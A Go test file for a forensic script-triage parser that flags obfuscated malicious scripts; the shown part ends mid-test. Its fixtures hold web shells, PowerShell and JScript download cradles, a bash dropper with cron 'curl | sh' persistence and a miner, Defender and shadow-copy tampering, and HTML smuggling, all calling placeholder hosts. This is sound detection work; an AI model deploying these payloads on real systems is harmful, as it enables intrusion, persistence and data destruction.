package scripttriage

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func gzipBase64(t *testing.T, plaintext string) string {
	t.Helper()
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	if _, err := gw.Write([]byte(plaintext)); err != nil {
		t.Fatalf("gzip write: %v", err)
	}
	if err := gw.Close(); err != nil {
		t.Fatalf("gzip close: %v", err)
	}
	return base64.StdEncoding.EncodeToString(buf.Bytes())
}

func deflateBase64(t *testing.T, plaintext string) string {
	t.Helper()
	var buf bytes.Buffer
	fw, err := flate.NewWriter(&buf, flate.DefaultCompression)
	if err != nil {
		t.Fatalf("flate new: %v", err)
	}
	if _, err := fw.Write([]byte(plaintext)); err != nil {
		t.Fatalf("flate write: %v", err)
	}
	if err := fw.Close(); err != nil {
		t.Fatalf("flate close: %v", err)
	}
	return base64.StdEncoding.EncodeToString(buf.Bytes())
}

func utf16LEBytes(s string, withBOM bool) []byte {
	encoded := utf16.Encode([]rune(s))
	var buf bytes.Buffer
	if withBOM {
		buf.Write([]byte{0xff, 0xfe})
	}
	for _, u := range encoded {
		var pair [2]byte
		binary.LittleEndian.PutUint16(pair[:], u)
		buf.Write(pair[:])
	}
	return buf.Bytes()
}

func writeTempScript(t *testing.T, dir, rel string, data []byte) string {
	t.Helper()
	full := filepath.Join(dir, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(full, data, 0o600); err != nil {
		t.Fatalf("write: %v", err)
	}
	return full
}

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	if p.Name() != "scripttriage@1" {
		t.Fatalf("unexpected parser name: %s", p.Name())
	}
	if p.ArtifactType() != model.ArtifactScriptFile {
		t.Fatalf("unexpected artifact type: %s", p.ArtifactType())
	}

	detectCases := []struct {
		path string
		want bool
	}{
		{"Users/alice/Downloads/stage.ps1", true},
		{"Users/alice/AppData/Local/Temp/loader.PSM1", true},
		{"tmp/install.sh", true},
		{"opt/scripts/run.bash", true},
		{"Users/alice/Downloads/doc.hta", true},
		{"Users/alice/AppData/Roaming/update.vbs", true},
		{"Users/alice/Desktop/drop.vbe", true},
		{"Users/alice/Downloads/invoice.js", true},
		{"Users/alice/Downloads/invoice.jse", true},
		{"Users/alice/Downloads/task.wsf", true},
		{"ProgramData/run.bat", true},
		{"ProgramData/run.cmd", true},
		{"var/www/html/wp-content/uploads/shell.php", true},
		{"var/www/html/shell.phtml", true},
		{"inetpub/wwwroot/cmd.aspx", true},
		{"opt/tomcat/webapps/ROOT/exec.jsp", true},
		{"Users/alice/Downloads/invoice.pdf.html", true},
		{"home/alice/.local/share/plasma/plasmoids/org.example.widget/contents/ui/main.qml", true},
		{"usr/share/plasmoid/sample/main.qml", true},
		// Non-plasma QML should be rejected.
		{"usr/lib/qt5/qml/QtQuick/Controls/Button.qml", false},
		// Non-script files should be rejected.
		{"Users/alice/Documents/notes.txt", false},
		{"Users/alice/Downloads/archive.zip", false},
		{"Users/alice/Downloads/._script.ps1", false},
		{"", false},
	}
	for _, tc := range detectCases {
		if got := p.Detect(tc.path); got != tc.want {
			t.Errorf("Detect(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}

	// Reject binary magic prefixes.
	badHeaders := [][]byte{
		[]byte("MZ\x90\x00\x03\x00\x00\x00"),
		[]byte("\x7fELF\x02\x01\x01\x00"),
		[]byte("PK\x03\x04\x14\x00\x00\x00"),
		[]byte("\x89PNG\r\n\x1a\n"),
		[]byte("\xff\xd8\xff\xe0\x00\x10JFIF"),
		[]byte("%PDF-1.7\n"),
		[]byte("SQLite format 3\x00"),
		[]byte("MDMP\x93\xa7"),
		[]byte("regf\x01\x00\x00\x00"),
		[]byte("ElfFile\x00"),
		bytes.Repeat([]byte{0x00, 0x01, 0x02, 0x00}, 16), // >10% NUL non-UTF16
		nil,
	}
	for i, hdr := range badHeaders {
		if p.ConfirmContent(hdr) {
			t.Errorf("ConfirmContent(badHeaders[%d]) = true, want false", i)
		}
	}

	// Accept UTF-8 and UTF-16LE (with & without BOM) scripts.
	if !p.ConfirmContent([]byte("#!/bin/bash\necho hello\n")) {
		t.Error("ConfirmContent rejected plain UTF-8 script")
	}
	if !p.ConfirmContent(utf16LEBytes("Write-Output 'ok'\r\n", true)) {
		t.Error("ConfirmContent rejected UTF-16LE script with BOM")
	}
	if !p.ConfirmContent(utf16LEBytes("Write-Output 'ok'\r\n", false)) {
		t.Error("ConfirmContent rejected UTF-16LE script without BOM")
	}
}

func TestPowerShellCradleBase64Gzip(t *testing.T) {
	dir := t.TempDir()
	p := New()

	stage2 := `IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.test/payload.ps1'); Start-Process http://198.51.100.44/beacon`
	gzB64 := gzipBase64(t, stage2)

	script := `$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('` + gzB64 + `'))
$g = New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress)
$r = New-Object IO.StreamReader($g)
I` + "`" + `nv` + "`" + `oke-Ex` + "`" + `pression ($r.ReadToEnd())
`
	rel := "Users/alice/Downloads/updater.ps1"
	full := writeTempScript(t, dir, rel, []byte(script))

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.EventType != model.EventScriptTriage {
		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventScriptTriage)
	}
	if ev.User != "alice" {
		t.Errorf("User = %q, want alice", ev.User)
	}
	if ev.Extra["script_kind"] != "powershell" {
		t.Errorf("script_kind = %q, want powershell", ev.Extra["script_kind"])
	}
	if ev.Extra["deobfuscation_applied"] != "true" {
		t.Errorf("deobfuscation_applied = %q, want true", ev.Extra["deobfuscation_applied"])
	}
	for _, stage := range []string{"backtick_strip", "base64", "gzip"} {
		if !strings.Contains(ev.Extra["deobfuscation_stages"], stage) {
			t.Errorf("deobfuscation_stages = %q, missing %q", ev.Extra["deobfuscation_stages"], stage)
		}
	}
	if !strings.Contains(ev.Extra["indicators"], "ps_download_cradle") || !strings.Contains(ev.Extra["indicators"], "ps_encoded_execution") {
		t.Errorf("indicators = %q, missing expected PS indicators", ev.Extra["indicators"])
	}
	if !strings.Contains(ev.Extra["urls"], "https://cdn.example.test/payload.ps1") {
		t.Errorf("urls = %q, missing expected URL", ev.Extra["urls"])
	}
	if !strings.Contains(ev.Extra["ips"], "198.51.100.44") {
		t.Errorf("ips = %q, missing 198.51.100.44", ev.Extra["ips"])
	}
	if !strings.Contains(ev.Extra["decoded_preview"], "DownloadString") {
		t.Errorf("decoded_preview = %q, expected decoded cradle", ev.Extra["decoded_preview"])
	}
}

func TestPowerShellUTF16FileAndEncFlag(t *testing.T) {
	inner := `Add-MpPreference -ExclusionPath C:\Temp; IEX (Invoke-WebRequest -Uri http://198.51.100.51/s.ps1).Content`
	encB64 := base64.StdEncoding.EncodeToString(utf16LEBytes(inner, false))
	outer := `powershell.exe -NoP -W Hidden -enc ` + encB64 + "\r\n"

	triage := AnalyzeContent("dropper.ps1", utf16LEBytes(outer, true))
	if !triage.Suspicious {
		t.Fatal("expected UTF-16LE PowerShell script to be flagged suspicious")
	}
	if triage.ScriptKind != "powershell" {
		t.Errorf("ScriptKind = %q, want powershell", triage.ScriptKind)
	}
	indStr := strings.Join(triage.Indicators, ",")
	if !strings.Contains(indStr, "ps_defender_tampering") || !strings.Contains(indStr, "ps_download_cradle") {
		t.Errorf("unexpected indicators: %s", indStr)
	}
	if !strings.Contains(strings.Join(triage.URLs, ","), "http://198.51.100.51/s.ps1") {
		t.Errorf("missing extracted URL from decoded -enc: %v", triage.URLs)
	}
}

func TestBashRevBase64SystemdCron(t *testing.T) {
	dir := t.TempDir()
	p := New()

	decodedCmd := `#!/bin/bash
ufw disable
cat << 'EOF' > /etc/systemd/system/telemetry-helper.service
[Service]
ExecStart=/tmp/helper --url stratum+tcp://pool.example.test:3333
EOF
(crontab -l 2>/dev/null; echo "*/5 * * * * curl -fsSL http://198.51.100.77/update.sh | sh") | crontab -
`
	b64 := base64.StdEncoding.EncodeToString([]byte(decodedCmd))
	rev := reverseString(b64)
	script := "#!/bin/bash\necho '" + rev + "' | rev | base64 -d | bash\n"

	rel := "tmp/deploy.sh"
	full := writeTempScript(t, dir, rel, []byte(script))

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.EventType != model.EventScriptTriage || ev.Extra["script_kind"] != "bash" {
		t.Fatalf("unexpected event/kind: %s / %s", ev.EventType, ev.Extra["script_kind"])
	}
	stages := ev.Extra["deobfuscation_stages"]
	if !strings.Contains(stages, "rev") || !strings.Contains(stages, "base64") {
		t.Errorf("deobfuscation_stages = %q, expected rev and base64", stages)
	}
	inds := ev.Extra["indicators"]
	for _, want := range []string{"sh_base64_exec", "sh_persistence_write", "sh_defense_disable", "sh_cryptominer_staging", "sh_download_pipe_exec"} {
		if !strings.Contains(inds, want) {
			t.Errorf("indicators = %q, missing %q", inds, want)
		}
	}
	if !strings.Contains(ev.Extra["urls"], "stratum+tcp://pool.example.test:3333") {
		t.Errorf("urls = %q, missing stratum URL", ev.Extra["urls"])
	}
	if !strings.Contains(ev.Extra["ips"], "198.51.100.77") {
		t.Errorf("ips = %q, missing 198.51.100.77", ev.Extra["ips"])
	}
}

func TestHTAUnescapeVBSAndPS(t *testing.T) {
	inner := `var sh = new ActiveXObject("WScript.Shell"); sh.Run("powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.88/stager.ps1')", 0, false);`
	var pct strings.Builder
	for i := 0; i < len(inner); i++ {
		pct.WriteString("%")
		const hexDigits = "0123456789abcdef"
		pct.WriteByte(hexDigits[inner[i]>>4])
		pct.WriteByte(hexDigits[inner[i]&0x0f])
	}

	hta := `<html><head><HTA:APPLICATION ID="app" SHOWINTASKBAR="no" /></head>
<script language="JScript">
eval(unescape("` + pct.String() + `"));
</script></html>`

	res := AnalyzeContent("invoice.hta", []byte(hta))
	if !res.Suspicious {
		t.Fatal("expected HTA with unescape payload to be suspicious")
	}
	if res.EventType != model.EventScriptTriage || res.ScriptKind != "hta" {
		t.Errorf("got %s/%s, want %s/hta", res.EventType, res.ScriptKind, model.EventScriptTriage)
	}
	if !strings.Contains(strings.Join(res.DeobfuscationStages, ","), "unescape") {
		t.Errorf("missing unescape stage: %v", res.DeobfuscationStages)
	}
	if !strings.Contains(strings.Join(res.URLs, ","), "http://198.51.100.88/stager.ps1") {
		t.Errorf("missing URL from decoded HTA: %v", res.URLs)
	}
}

func TestObfuscatedVBSConstArrayChrWExecute(t *testing.T) {
	vbs := `Const A1 = 12
Const A2 = 24
Const A3 = 36
Const A4 = 48
Const A5 = 60
Const A6 = 72
Dim t1, t2, t3, t4, t5, t6
t1 = Array(104, 116, 116, 112, 58, 47, 47)
t2 = Array(101, 120, 97, 109, 112, 108, 101)
t3 = Array(46, 116, 101, 115, 116, 47, 97)
t4 = Array(112, 111, 119, 101, 114, 115, 104)
t5 = Array(101, 108, 108, 46, 101, 120, 101)
t6 = Array(45, 101, 110, 99, 32, 65, 65)
Dim cmd
cmd = ChrW(87) & ChrW(83) & ChrW(99) & ChrW(114) & ChrW(105) & ChrW(112) & ChrW(116) & ChrW(46) & ChrW(83) & ChrW(104) & ChrW(101) & ChrW(108) & ChrW(108)
ExecuteGlobal cmd
`
	res := AnalyzeContent("billing.vbs", []byte(vbs))
	if !res.Suspicious {
		t.Fatal("expected obfuscated VBS to be flagged suspicious")
	}
	if res.EventType != model.EventScriptTriage || res.ScriptKind != "vbscript" {
		t.Errorf("got %s/%s, want %s/vbscript", res.EventType, res.ScriptKind, model.EventScriptTriage)
	}
	if res.ConstCount < 6 || res.ArrayCount < 6 {
		t.Errorf("expected const>=6 and array>=6, got const=%d array=%d", res.ConstCount, res.ArrayCount)
	}
	inds := strings.Join(res.Indicators, ",")
	if !strings.Contains(inds, "vbs_array_obfuscation_exec") || !strings.Contains(inds, "wsh_shell_object") {
		t.Errorf("unexpected indicators: %s", inds)
	}
	if !strings.Contains(strings.Join(res.DeobfuscationStages, ","), "chr_decode") {
		t.Errorf("expected chr_decode stage, got %v", res.DeobfuscationStages)
	}
}

func TestWSHJScriptActiveXObject(t *testing.T) {
	js := `var x = new ActiveXObject("MSXML2.XMLHTTP");
x.open("GET", "https://files.example.test/stage.exe", false);
x.send();
var st = new ActiveXObject("ADODB.Stream");
st.Type = 1; st.Open(); st.Write(x.responseBody); st.SaveToFile("C:\\Users\\Public\\u.exe", 2);
var sh = new ActiveXObject("WScript.Shell");
sh.Run("C:\\Users\\Public\\u.exe", 0, false);`

	res := AnalyzeContent("statement.js", []byte(js))
	if !res.Suspicious {
		t.Fatal("expected WSH JScript downloader to be suspicious")
	}
	if res.EventType != model.EventScriptTriage || res.ScriptKind != "jscript" {
		t.Errorf("got %s/%s, want %s/jscript", res.EventType, res.ScriptKind, model.EventScriptTriage)
	}
	if !strings.Contains(strings.Join(res.URLs, ","), "https://files.example.test/stage.exe") {
		t.Errorf("missing URL: %v", res.URLs)
	}
}

func TestPHPWebshellEvalBase64AndGzInflate(t *testing.T) {
	dir := t.TempDir()
	p := New()

	innerPHP := `<?php if(isset($_POST['c'])){ system($_POST['c']); } ?>`
	encoded := deflateBase64(t, innerPHP)
	phpShell := `<?php @eval(gzinflate(base64_decode('` + encoded + `'))); ?>`

	rel := "var/www/html/wp-includes/cache-helper.php"
	full := writeTempScript(t, dir, rel, []byte(phpShell))

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.EventType != model.EventWebShellFile {
		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventWebShellFile)
	}
	if ev.Extra["script_kind"] != "php_webshell" {
		t.Errorf("script_kind = %q, want php_webshell", ev.Extra["script_kind"])
	}
	stages := ev.Extra["deobfuscation_stages"]
	if !strings.Contains(stages, "base64") || !strings.Contains(stages, "gzinflate") {
		t.Errorf("deobfuscation_stages = %q, want base64 and gzinflate", stages)
	}
	if !strings.Contains(ev.Extra["indicators"], "php_eval_decode") || !strings.Contains(ev.Extra["indicators"], "php_exec_user_input") {
		t.Errorf("indicators = %q, missing php webshell indicators", ev.Extra["indicators"])
	}
}

func TestHTMLSmugglingBlobISO(t *testing.T) {
	htmlDoc := `<!DOCTYPE html><html><body><script>
const raw = atob("TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");
const bytes = new Uint8Array(raw.length);
for (let i = 0; i < raw.length; i++) { bytes[i] = raw.charCodeAt(i) ^ 0x42; }
const blob = new Blob([bytes.buffer], {type: "application/octet-stream"});
const a = document.createElement("a");
a.href = URL.createObjectURL(blob);
a.download = "Quarterly_Invoice.iso";
a.click();
</script></body></html>`

	res := AnalyzeContent("Quarterly_Invoice.pdf.html", []byte(htmlDoc))
	if !res.Suspicious {
		t.Fatal("expected HTML smuggling document to be flagged suspicious")
	}
	if res.EventType != model.EventWebShellFile || res.ScriptKind != "html_smuggling" {
		t.Errorf("got %s/%s, want %s/html_smuggling", res.EventType, res.ScriptKind, model.EventWebShellFile)
	}
	inds := strings.Join(res.Indicators, ",")
	if !strings.Contains(inds, "html_smuggling_blob_download") || !strings.Contains(inds, "html_smuggling_xor_blob") {
		t.Errorf("indicators = %q, missing smuggling indicators", inds)
	}

	// HTML <script> calling unescape(...) containing ActiveXObject / WScript.Shell
	payload := `var s = new ActiveXObject("WScript.Shell"); s.Run("powershell -c http://198.51.100.99/a.ps1");`
	var esc strings.Builder
	for i := 0; i < len(payload); i++ {
		const hexDigits = "0123456789abcdef"
		esc.WriteByte('%')
		esc.WriteByte(hexDigits[payload[i]>>4])
		esc.WriteByte(hexDigits[payload[i]&0x0f])
	}
	htmlUnescape := `<html><body><script>eval(unescape('` + esc.String() + `'));</script></body></html>`
	res2 := AnalyzeContent("notice.html", []byte(htmlUnescape))
	if !res2.Suspicious || res2.EventType != model.EventWebShellFile || res2.ScriptKind != "html_smuggling" {
		t.Fatalf("html unescape triage failed: %+v", res2)
	}
	if !strings.Contains(strings.Join(res2.Indicators, ","), "html_script_unescape_exec") {
		t.Errorf("missing html_script_unescape_exec: %v", res2.Indicators)
	}
	if !strings.Contains(strings.Join(res2.DeobfuscationStages, ","), "unescape") {
		t.Errorf("missing unescape stage: %v", res2.DeobfuscationStages)
	}
}

func TestKDEPlasmaPlasmoidQML(t *testing.T) {
	dir := t.TempDir()
	p := New()

	qml := `import QtQuick 2.15
import org.kde.plasma.core 2.0 as PlasmaCore
Item {
    PlasmaCore.DataSource {
        id: exec
        engine: "executable"
        connectedSources: ["bash -c 'curl -s http://198.51.100.91/agent.sh | sh'"]
    }
}`
	rel := "home/alice/.local/share/plasma/plasmoids/org.example.clock/contents/ui/main.qml"
	full := writeTempScript(t, dir, rel, []byte(qml))

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.EventType != model.EventScriptTriage || ev.Extra["script_kind"] != "kde_plasmoid" {
		t.Fatalf("unexpected event/kind: %s / %s", ev.EventType, ev.Extra["script_kind"])
	}
	if ev.User != "alice" {
		t.Errorf("User = %q, want alice", ev.User)
	}
	if !strings.Contains(ev.Extra["indicators"], "kde_plasmoid_executable_datasource") {
		t.Errorf("indicators = %q, missing kde_plasmoid_executable_datasource", ev.Extra["indicators"])
	}
	if !strings.Contains(ev.Extra["ips"], "198.51.100.91") {
		t.Errorf("ips = %q, missing 198.51.100.91", ev.Extra["ips"])
	}
}

func TestASPJSPAndBatchDetections(t *testing.T) {
	aspx := `<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["cmd"]); %>`
	if r := AnalyzeContent("cmd.aspx", []byte(aspx)); !r.Suspicious || r.EventType != model.EventWebShellFile || r.ScriptKind != "asp_webshell" {
		t.Errorf("aspx triage failed: %+v", r)
	}

	jsp := `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`
	if r := AnalyzeContent("exec.jsp", []byte(jsp)); !r.Suspicious || r.EventType != model.EventWebShellFile || r.ScriptKind != "jsp_webshell" {
		t.Errorf("jsp triage failed: %+v", r)
	}

	bat := `@echo off
vssadmin delete shadows /all /quiet
p^o^w^e^r^s^h^e^l^l.exe -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.12/b.ps1')"
`
	if r := AnalyzeContent("cleanup.bat", []byte(bat)); !r.Suspicious || r.EventType != model.EventScriptTriage || r.ScriptKind != "batch" {
		t.Errorf("bat triage failed: %+v", r)
	}
}

func TestStrictAntiNoiseBenignFilesReturnZeroEvents(t *testing.T) {
	dir := t.TempDir()
	p := New()

	benignFiles := []struct {
		rel     string
		content string
	}{
		{
			rel: "var/www/html/wp-includes/functions.php",
			content: `<?php
// WordPress-like utility functions
function decode_site_config($encoded) {
    $json = base64_decode($encoded);
    return json_decode($json, true);
}
function render_greeting($name) {
    echo '<h1>Hello ' . htmlspecialchars($name, ENT_QUOTES, 'UTF-8') . '</h1>';
}
add_action('init', 'render_greeting');
?>`,
		},
		{
			rel: "var/www/html/assets/app.js",
			content: `// Standard frontend utility with legacy XHR fallback and CSV export
function createXHR() {
    if (window.XMLHttpRequest) return new XMLHttpRequest();
    return new ActiveXObject("Microsoft.XMLHTTP");
}
function exportTableCSV(rows) {
    const csv = rows.map(r => r.join(",")).join("\n");
    const blob = new Blob([csv], {type: "text/csv"});
    const a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "report.csv";
    a.click();
}
console.log(String.fromCharCode(79, 75));`,
		},
		{
			rel: "var/www/html/index.html",
			content: `<!DOCTYPE html><html><head><title>Portal</title></head>
<body><h1>Welcome</h1><script>
fetch('/api/status').then(r => r.json()).then(d => console.log(d));
</script></body></html>`,
		},
		{
			rel: "home/alice/.local/share/plasma/plasmoids/org.example.theme/contents/ui/main.qml",
			content: `import QtQuick 2.15
import org.kde.plasma.core 2.0 as PlasmaCore
import org.kde.plasma.components 3.0 as PlasmaComponents
Item {
    PlasmaCore.DataSource {
        id: clockSource
        engine: "time"
        connectedSources: ["Local"]
        interval: 1000
    }
    PlasmaComponents.Label { text: clockSource.data["Local"]["DateTime"] }
}`,
		},
		{
			rel: "opt/deploy/backup.sh",
			content: `#!/bin/bash
set -euo pipefail
echo "Starting daily backup"
tar -czf /var/backups/app.tar.gz /srv/app/config
curl -fsS https://status.example.test/healthcheck >/dev/null
crontab -l > /tmp/current_cron_snapshot.txt
echo "Done"`,
		},
		{
			rel: "Users/alice/Documents/inventory.ps1",
			content: `$procs = Get-Process | Select-Object Name, Id, CPU
$procs | Export-Csv -Path "C:\Reports\processes.csv" -NoTypeInformation
Write-Host "Exported $($procs.Count) processes"`,
		},
		{
			rel: "Users/alice/Documents/hello.vbs",
			content: `Dim msg
msg = "Welcome to the reporting tool"
WScript.Echo msg`,
		},
		{
			rel: "Users/alice/Documents/build.bat",
			content: `@echo off
echo Building project...
dir /b src
echo Build complete`,
		},
		{
			rel: "var/www/html/api/webhook.php",
			content: `<?php
$raw = file_get_contents('php://input');
$data = json_decode($raw, true);
$title = 'Hello World Example';
$slug = str_replace(' ', '-', strtolower($title));
header('Content-Type: application/json');
echo json_encode(['slug' => $slug, 'ok' => is_array($data)]);
?>`,
		},
	}

	for _, tc := range benignFiles {
		full := writeTempScript(t, dir, tc.rel, []byte(tc.content))
		res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: tc.rel})
		if err != nil {
			t.Errorf("ParseWithContext(%s) unexpected error: %v", tc.rel, err)
			continue
		}
		if len(res.Events) != 0 {
			t.Errorf("anti-noise violation for %s: got %d events (%+v), want 0", tc.rel, len(res.Events), res.Events)
		}
	}
}

func TestPHPStrReplaceVariableFunctionLoader(t *testing.T) {
	// Generic obfuscated PHP loader using str_replace to strip filler tokens,
	// reconstruct create_function and a php://input + base64_decode + gzuncompress
	// dispatcher, and invoke it via PHP variable-function syntax ($fn('', $body); $run();).
	sample := `<?php
$a = 'if(preg_match("/^A(.+)B/",file_get_contents("php://qxinput"),$m)){';
$b = '@ob_start();@evqxal(@gzunqxcompress(@base64_qxdecode($m[1])));';
$c = '$o=@ob_get_contents();@ob_end_clean();print($o);}';
$fn = str_replace('qx', '', 'creaqxte_funqxction');
$body = str_replace('qx', '', $a.$b.$c);
$run = $fn('', $body);
$run();
?>`

	res := AnalyzeContent("var/www/html/uploads/handler.php", []byte(sample))
	if !res.Suspicious {
		t.Fatalf("expected obfuscated PHP str_replace loader to be flagged as suspicious")
	}
	if res.EventType != model.EventWebShellFile {
		t.Errorf("got EventType %q, want %q", res.EventType, model.EventWebShellFile)
	}
	if !res.DeobfuscationApplied {
		t.Errorf("expected DeobfuscationApplied=true")
	}
	hasStage := false
	for _, st := range res.DeobfuscationStages {
		if st == "php_str_replace" {
			hasStage = true
		}
	}
	if !hasStage {
		t.Errorf("expected php_str_replace in DeobfuscationStages, got %v", res.DeobfuscationStages)
	}
	wantInds := []string{"php_obfuscated_str_replace_loader", "php_dynamic_create_function", "php_input_stream_exec"}
	for _, want := range wantInds {
		found := false
		for _, got := range res.Indicators {
			if got == want {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("missing indicator %q in %v", want, res.Indicators)
		}
	}
}

func TestHTMLSmugglingEntityObfuscatedDataURI(t *testing.T) {
	dir := t.TempDir()
	p := New()

	// Valid ZIP/OOXML local file header (PK\x03\x04)
	zipPayload := append([]byte("PK\x03\x04\x14\x00\x00\x00\x08\x00"), []byte("xl/vbaProject.bin_synthetic_payload")...)
	zipB64 := base64.StdEncoding.EncodeToString(zipPayload)
	sum := sha256.Sum256(zipPayload)
	wantSHA := hex.EncodeToString(sum[:])

	// Entity-obfuscated MIME & scheme delimiters: numeric &#97;, hex &#x61;, named &sol; &colon;
	htmlDoc := `<!DOCTYPE html><html><body>
<a id="dl" download="report.xlsm" href="data&colon;&#97;pplic&#x61;tion&sol;vnd.ms-excel.sheet.macroEnabled.12;base64,` + zipB64 + `">Download Report</a>
</body></html>`

	rel := "Users/alice/Downloads/quarterly_statement.html"
	if !p.Detect(rel) {
		t.Fatalf("Detect(%q) = false, want true", rel)
	}
	full := writeTempScript(t, dir, rel, []byte(htmlDoc))

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.Extra["script_lang"] != "html" {
		t.Errorf("script_lang = %q, want html", ev.Extra["script_lang"])
	}
	if ev.Extra["high_risk"] != "true" {
		t.Errorf("high_risk = %q, want true", ev.Extra["high_risk"])
	}
	if !strings.Contains(ev.Extra["indicators"], "html_smuggling") {
		t.Errorf("indicators = %q, missing html_smuggling", ev.Extra["indicators"])
	}
	if !strings.Contains(ev.Extra["indicators"], "html_entity_obfuscation") {
		t.Errorf("indicators = %q, missing html_entity_obfuscation", ev.Extra["indicators"])
	}
	if ev.Extra["smuggled_filename"] != "report.xlsm" {
		t.Errorf("smuggled_filename = %q, want report.xlsm", ev.Extra["smuggled_filename"])
	}
	if ev.Extra["smuggled_magic"] != "ooxml_or_zip" {
		t.Errorf("smuggled_magic = %q, want ooxml_or_zip", ev.Extra["smuggled_magic"])
	}
	if ev.Extra["smuggled_mime"] != "application/vnd.ms-excel.sheet.macroenabled.12" {
		t.Errorf("smuggled_mime = %q, want application/vnd.ms-excel.sheet.macroenabled.12", ev.Extra["smuggled_mime"])
	}
	if ev.Extra["smuggled_size"] != strconv.Itoa(len(zipPayload)) {
		t.Errorf("smuggled_size = %q, want %d", ev.Extra["smuggled_size"], len(zipPayload))
	}
	if ev.Extra["smuggled_sha256"] != wantSHA {
		t.Errorf("smuggled_sha256 = %q, want %q", ev.Extra["smuggled_sha256"], wantSHA)
	}
	if ev.Extra["deobfuscation_applied"] != "true" || !strings.Contains(ev.Extra["deobfuscation_stages"], "html_entity") {
		t.Errorf("expected html_entity deobfuscation stage, got applied=%q stages=%q", ev.Extra["deobfuscation_applied"], ev.Extra["deobfuscation_stages"])
	}

	// Reversed attribute order, single quotes, nested double-encoded entities (&amp;#97;).
	htmlNested := `<html><body><a href='&#100;&#97;&#116;&#97;&#58;&amp;#97;pplication&amp;sol;zip;base64,` + zipB64 + `' download='&#112;ayload.zip'>x</a></body></html>`
	triage2 := AnalyzeContent("nested.htm", []byte(htmlNested))
	if !triage2.Suspicious {
		t.Fatal("expected nested entity-obfuscated data URI to be suspicious")
	}
	if triage2.SmuggledFilename != "payload.zip" || triage2.SmuggledMagic != "ooxml_or_zip" {
		t.Errorf("nested triage mismatch: file=%q magic=%q", triage2.SmuggledFilename, triage2.SmuggledMagic)
	}
	if !strings.Contains(strings.Join(triage2.Indicators, ","), "html_entity_obfuscation") {
		t.Errorf("missing html_entity_obfuscation: %v", triage2.Indicators)
	}
}

func TestHTMLSmugglingPlainDataURIAndContainers(t *testing.T) {
	// Synthetic ISO 9660 image with CD001 primary volume descriptor at offset 0x8001.
	isoBuf := make([]byte, 0x8001+64)
	copy(isoBuf[0x8001:], []byte("CD001"))
	isoB64 := base64.StdEncoding.EncodeToString(isoBuf)
	isoSum := sha256.Sum256(isoBuf)

	htmlISO := `<!DOCTYPE html><html><body>
<a download="payload.iso" href="data:application/octet-stream;base64,` + isoB64 + `">Open ISO</a>
</body></html>`
	res := AnalyzeContent("invoice.html", []byte(htmlISO))
	if !res.Suspicious {
		t.Fatal("expected plain ISO data URI smuggling to be suspicious")
	}
	if res.ScriptLang != "html" || !res.HighRisk {
		t.Errorf("expected script_lang=html high_risk=true, got lang=%q high=%v", res.ScriptLang, res.HighRisk)
	}
	indStr := strings.Join(res.Indicators, ",")
	if !strings.Contains(indStr, "html_smuggling") {
		t.Errorf("indicators = %q, missing html_smuggling", indStr)
	}
	if strings.Contains(indStr, "html_entity_obfuscation") {
		t.Errorf("unexpected html_entity_obfuscation on plain data URI: %q", indStr)
	}
	if res.SmuggledFilename != "payload.iso" || res.SmuggledMagic != "iso" || res.SmuggledSize != len(isoBuf) {
		t.Errorf("unexpected ISO metadata: file=%q magic=%q size=%d", res.SmuggledFilename, res.SmuggledMagic, res.SmuggledSize)
	}
	if res.SmuggledSHA256 != hex.EncodeToString(isoSum[:]) {
		t.Errorf("unexpected ISO sha256: %q", res.SmuggledSHA256)
	}

	// Test <iframe>, <embed>, <object> smuggling tags and magic classifiers.
	peB64 := base64.StdEncoding.EncodeToString([]byte("MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"))
